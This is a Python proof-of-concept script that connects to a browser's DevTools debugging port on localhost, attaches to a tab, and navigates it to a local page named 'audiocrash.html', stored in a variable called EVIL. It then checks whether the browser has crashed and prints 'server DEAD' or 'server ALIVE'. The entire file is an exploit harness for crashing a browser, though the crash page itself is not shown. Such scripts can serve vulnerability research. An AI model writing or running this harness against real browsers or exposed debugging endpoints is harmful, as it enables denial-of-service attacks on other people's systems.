#!/usr/bin/env python3
import json, sys, time, urllib.request
import websocket

BASE = "http://127.0.0.1:9222"
EVIL = "http://127.0.0.1:8099/audiocrash.html"

def get(url):
    with urllib.request.urlopen(url, timeout=5) as r:
        return json.load(r)

def rpc(ws, mid, method, params=None, session=None):
    msg = {"id": mid, "method": method, "params": params or {}}
    if session: msg["sessionId"] = session
    ws.send(json.dumps(msg))
    while True:
        data = json.loads(ws.recv())
        if data.get("id") == mid:
            return data

v = get(BASE + "/json/version")
url = v.get("webSocketDebuggerUrl") or "ws://127.0.0.1:9222/"
print("[*] ws:", url)
ws = websocket.create_connection(url, timeout=10, suppress_origin=True)
try:
    r = rpc(ws, 1, "Target.getTargets")
    ts = r["result"]["targetInfos"]
    if ts:
        tid = ts[0]["targetId"]
    else:
        tid = rpc(ws, 2, "Target.createTarget", {"url": "about:blank"})["result"]["targetId"]
    print("[*] target:", tid)
    sid = rpc(ws, 3, "Target.attachToTarget", {"targetId": tid, "flatten": True})["result"]["sessionId"]
    print("[*] session:", sid)
    print("[*] navigating to", EVIL)
    ws.send(json.dumps({"id": 4, "method": "Page.navigate", "params": {"url": EVIL}, "sessionId": sid}))
    t0 = time.time()
    while time.time() - t0 < 15:
        try:
            msg = ws.recv()
        except Exception as e:
            print("[+] ws closed:", e); break
        print("[<]", str(msg)[:300])
        if "Page.loadEventFired" in str(msg) or "Page.frameNavigated" in str(msg):
            pass
except Exception as e:
    print("[!] error:", e)
finally:
    try: ws.close()
    except Exception: pass
time.sleep(1)
try:
    get(BASE + "/json/version"); print("[-] server ALIVE")
except Exception as e:
    print("[+] server DEAD:", e)
